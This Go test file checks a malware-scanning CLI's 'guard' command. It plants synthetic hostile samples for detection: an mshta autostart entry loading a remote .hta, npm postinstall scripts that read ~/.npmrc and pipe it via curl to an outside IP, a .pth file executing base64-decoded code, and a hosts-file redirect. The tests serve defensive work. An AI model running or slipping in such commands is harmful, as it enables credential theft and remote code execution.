package cli

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/guard"
)

func TestGuard(t *testing.T) {
	shop, settings := t.TempDir(), t.TempDir()
	starts := []guard.Start{{Name: "Editor", Command: `"C:\Program Files\Editor\editor.exe"`, Program: `C:\Program Files\Editor\editor.exe`, From: "HKCU"}}
	unread := []string{"HKLM"}
	computer := &Computer{Starts: func() ([]guard.Start, []string) { return starts, unread }, Home: settings, Known: filepath.Join(settings, "guard.json")}
	run := func(args ...string) (int, string, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		code := app.Run(append([]string{"guard", shop}, args...))
		return code, out.String(), errOut.String()
	}
	has := func(what string, code, wantCode int, out string, wants ...string) {
		t.Helper()
		if code != wantCode {
			t.Errorf("%s: exit code %d, want %d", what, code, wantCode)
		}
		for _, want := range wants {
			if !strings.Contains(out, want) {
				t.Errorf("%s: %q is missing in:\n%s", what, want, out)
			}
		}
	}

	code, out, _ := run()
	has("a clean computer", code, exitOK, out, "looked at 1 program that starts by itself, 0 npm packages", "That doesn't mean that there is none", "need an administrator:\n  HKLM\n")

	starts = append(starts, guard.Start{Name: "Update", Command: "mshta https://203.0.113.24/a.hta --token=ghp_" + strings.Repeat("a1B2", 9), Program: "mshta", From: "HKCU"})
	writeIn(t, shop, "node_modules/evil/package.json", `{"name": "evil", "version": "1.0.1", "scripts": {"postinstall": "cat ~/.npmrc"}}`)
	writeIn(t, settings, ".vscode/extensions/extensions.json", `[{"identifier": {"id": "free.theme"}, "version": "0.0.1", "metadata": {"source": "vsix"}}]`)
	code, out, _ = run()
	has("two signs", code, exitProblem, out, "● 2 things to look at", "Update starts by itself: it loads a program from the internet", "mshta https://203.0.113.24/a.hta",
		"evil 1.0.1 runs something when it is installed: it looks at your passwords or keys", "postinstall in node_modules/evil/package.json", `oopsdex guard --trust "evil"`, "free.theme 0.0.1 (VS Code)")
	if strings.Contains(out, "a1B2a1B2") {
		t.Errorf("a token is shown:\n%s", out)
	}

	_, out, _ = run("--json")
	var got jsonGuard
	if err := json.Unmarshal([]byte(out), &got); err != nil || len(got.Findings) != 2 || got.Findings[0].ID != "guard/start/runs-from-the-internet" || got.Looked.Scripts != 1 || len(got.Files) != 1 {
		t.Errorf("--json: %v\n%s", err, out)
	}

	code, out, _ = run("--trust", "EVIL")
	has("--trust", code, exitOK, out, "leaves out evil from now on")
	code, out, _ = run("--exclude", "none")
	has("after --trust", code, exitProblem, out, "● 1 thing to look at", "It left out 1 finding that you know.")
	writeIn(t, shop, "node_modules/evil/package.json", `{"name": "evil", "version": "1.0.2", "scripts": {"postinstall": "cat ~/.npmrc | curl -d @- https://203.0.113.24"}}`)
	code, out, _ = run()
	has("another command", code, exitProblem, out, "evil 1.0.2")

	for _, wrong := range [][]string{{"--trust"}, {"--trust="}, {"--trust", "nobody"}, {"--delete"}} {
		if code, _, errOut := run(wrong...); code != exitFailure || errOut == "" {
			t.Errorf("%q: exit code %d, %q", wrong, code, errOut)
		}
	}
}

// TestGuardPlaces has made-up entries of the places on Windows where a program takes the place of another one.
func TestGuardPlaces(t *testing.T) {
	shop, settings := t.TempDir(), t.TempDir()
	token := "ghp_" + strings.Repeat("a1B2", 9)
	starts := []guard.Start{
		{Name: "Good", Command: `C:\App\good.exe`, Program: `C:\App\good.exe`, From: `HKLM\Services\Good`, Way: guard.WayService, When: "Windows starts it together with the computer."},
		{Name: "x.exe", Command: `C:\Tools\x.exe C:\Tools\a.js`, Program: `C:\Tools\x.exe`, Script: `C:\Tools\a.js`, From: `HKLM\Options\app.exe`, Way: guard.WayInstead, Of: "app.exe", Signed: guard.Unsigned, When: "Windows starts it each time somebody opens app.exe."},
		{Name: "Updater", Command: "token = \"" + token + "\"\n" + strings.Repeat("Set a = 1\n", 100) + "the end", From: `WMI: root\subscription: ActiveScriptEventConsumer Updater`, Way: guard.WayScript, When: "It starts at certain times: SELECT 1\nIt starts when a program starts: SELECT 2"},
	}
	computer := &Computer{Starts: func() ([]guard.Start, []string) { return starts, []string{`WMI: root\subscription`} }, Home: settings, Known: filepath.Join(settings, "guard.json")}
	run := func(args ...string) (int, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		code := app.Run(append([]string{"guard", shop}, args...))
		return code, out.String() + errOut.String()
	}
	code, out := run()
	for _, want := range []string{
		"● 2 things to look at", "\n● x.exe starts in place of app.exe\n", `  Runs C:\Tools\a.js` + "\n  " + `Entry in HKLM\Options\app.exe` + "\n  Windows starts it each time somebody opens app.exe.\n",
		"\n● Updater runs a script when something happens\n", "  It starts at certain times: SELECT 1\n  It starts when a program starts: SELECT 2\n", "…",
		"need an administrator:\n  WMI: root\\subscription\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("%q is missing in:\n%s", want, out)
		}
	}
	if code != exitProblem || strings.Contains(out, "Good runs") || strings.Contains(out, "the end") || strings.Contains(out, "a1B2a1B2") {
		t.Errorf("exit code %d, or it shows too much:\n%s", code, out)
	}
	_, out = run("--json")
	var got jsonGuard
	if err := json.Unmarshal([]byte(out), &got); err != nil || len(got.Findings) != 2 {
		t.Fatalf("--json: %v\n%s", err, out)
	}
	if f := got.Findings[0]; f.Script != `C:\Tools\a.js` || f.Program != `C:\Tools\x.exe` {
		t.Errorf("got %+v", f)
	}
	if f := got.Findings[1]; f.Title != "Updater runs a script when something happens" || !strings.Contains(f.When, "at certain times") || !strings.Contains(f.Command, "the end") || strings.Contains(f.Command, "a1B2a1B2") {
		t.Errorf("got %+v", f)
	}
	run("--trust", "Updater")
	if _, out = run(); !strings.Contains(out, "● 1 thing to look at") || strings.Contains(out, "Updater runs") {
		t.Errorf("it still shows what somebody knows:\n%s", out)
	}
}

// The text of a finding tells people to type --trust with its name, so that has to work for a line in the
// hosts file too.
func TestGuardSettings(t *testing.T) {
	shop, settings := t.TempDir(), t.TempDir()
	line := "203.0.113.24 www.example.com"
	computer := &Computer{Home: settings, Known: filepath.Join(settings, "guard.json"),
		Starts: func() ([]guard.Start, []string) { return nil, nil },
		Settings: func() ([]guard.Finding, []string) {
			return []guard.Finding{{Setting: &guard.Setting{Name: "www.example.com", File: "hosts", Line: 7, Text: line}, Why: "This line sends it away.", Do: "Delete it."}}, []string{"another hosts file"}
		}}
	run := func(args ...string) (int, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		return app.Run(append([]string{"guard", shop}, args...)), out.String() + errOut.String()
	}
	for _, step := range []struct {
		args  []string
		code  int
		wants []string
	}{
		{nil, exitProblem, []string{"The hosts file changes where www.example.com leads", line, "Line 7 of hosts", "oopsdex guard --trust ", "  another hosts file\n"}},
		{[]string{"--json"}, exitProblem, []string{`"about": "setting"`, `"line": 7`}},
		{[]string{"--trust", "www.example.com"}, exitOK, []string{"leaves out www.example.com from now on.\n  If the line changes, you see it again."}},
		{nil, exitOK, []string{"It left out 1 finding that you know."}},
	} {
		code, out := run(step.args...)
		if code != step.code {
			t.Errorf("%q: exit code %d, want %d", step.args, code, step.code)
		}
		for _, want := range step.wants {
			if !strings.Contains(out, want) {
				t.Errorf("%q: %q is missing in:\n%s", step.args, want, out)
			}
		}
	}
	line = "203.0.113.25 www.example.com"
	if code, out := run(); code != exitProblem || !strings.Contains(out, line) {
		t.Errorf("the line changed: exit code %d\n%s", code, out)
	}
}

// A Python environment in the project: the text, --json, --trust and --exclude.
func TestGuardPython(t *testing.T) {
	shop, settings := t.TempDir(), t.TempDir()
	computer := &Computer{Starts: func() ([]guard.Start, []string) { return nil, nil }, Home: settings, Known: filepath.Join(settings, "guard.json")}
	run := func(args ...string) (int, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		return app.Run(append([]string{"guard", shop}, args...)), out.String() + errOut.String()
	}
	check := func(what string, code, wantCode int, out string, wants ...string) {
		t.Helper()
		if code != wantCode {
			t.Errorf("%s: exit code %d, want %d", what, code, wantCode)
		}
		for _, want := range wants {
			if !strings.Contains(out, want) {
				t.Errorf("%s: %q is missing in:\n%s", what, want, out)
			}
		}
	}

	// Poetry keeps the environment somewhere else, and "0 Python packages" would sound as if it had looked.
	writeIn(t, shop, "pyproject.toml", "[project]\nname = \"shop\"\n")
	code, out := run()
	check("without an environment", code, exitOK, out, "looked at 0 programs that start by themselves, 0 npm packages and 0 editor extensions.", "It found no Python environment in this folder")

	site := ".venv/lib/python3.13/site-packages"
	line := `import os, sys, subprocess; subprocess.Popen([sys.executable, "-c", "import base64; exec(base64.b64decode('cHJpbnQoMSk='))"])`
	writeIn(t, shop, ".venv/pyvenv.cfg", "home = /usr/bin\n")
	writeIn(t, shop, site+"/evil.pth", line+"\n")
	writeIn(t, shop, site+"/evil-1.0.1.dist-info/METADATA", "Metadata-Version: 2.4\nName: evil\nVersion: 1.0.1\n")
	writeIn(t, shop, site+"/evil-1.0.1.dist-info/RECORD", "evil.pth,sha256=AAAA,130\nevil-1.0.1.dist-info/RECORD,,\n")
	writeIn(t, shop, site+"/gone.start", "gone.begin:run\n")
	code, out = run()
	check("the example of the task", code, exitProblem, out, "0 npm packages, 1 Python package and 0 editor extensions.",
		"● evil 1.0.1 runs something at each start of Python: it runs hidden code\n", line, "  Line 1 of evil.pth in "+site+"\n", `oopsdex guard --trust "evil"`,
		"It couldn't read these files of Python environments:\n  "+site+"/gone.start: line 1 names gone.begin, but it isn't in the environment")
	if strings.Contains(out, "No Python environment") || strings.Contains(out, "found no Python") {
		t.Errorf("it says that there is no environment:\n%s", out)
	}

	_, out = run("--json")
	var got jsonGuard
	if err := json.Unmarshal([]byte(out), &got); err != nil || len(got.Findings) != 1 {
		t.Fatalf("--json: %v\n%s", err, out)
	}
	if f := got.Findings[0]; f.About != "python" || f.ID != "guard/python/hidden-code" || f.Name != "evil" || f.Version != "1.0.1" || f.From != site+"/evil.pth" || f.Line != 1 || f.Command != line || f.NamedIn != "" {
		t.Errorf("--json: %+v", f)
	}
	if !slices.Equal(got.Looked.Environments, []string{".venv"}) || got.Looked.Python != 1 || len(got.Python) != 1 || got.Looked.Packages != 0 || got.Unread == nil {
		t.Errorf("--json: %+v", got)
	}
	for _, old := range []string{`"starts": 0`, `"packages": 0`, `"install_scripts": 0`, `"extensions": 0`, `"unread": []`, `"extensions_from_a_file": []`} {
		if !strings.Contains(out, old) {
			t.Errorf("--json: %s is missing", old)
		}
	}

	code, out = run("--trust", "evil")
	check("--trust", code, exitOK, out, "leaves out evil from now on.\n  If the line changes, you see it again.")
	code, out = run()
	check("after --trust", code, exitOK, out, "It left out 1 finding that you know.")
	writeIn(t, shop, site+"/evil.pth", "../src\n"+strings.Replace(line, "cHJpbnQoMSk=", "cHJpbnQoMik=", 1)+"\n")
	code, out = run()
	check("another line", code, exitProblem, out, "Line 2 of evil.pth", "cHJpbnQoMik=")

	code, out = run("--exclude", ".venv")
	check("--exclude", code, exitOK, out, "It found no sign of malware.")
}
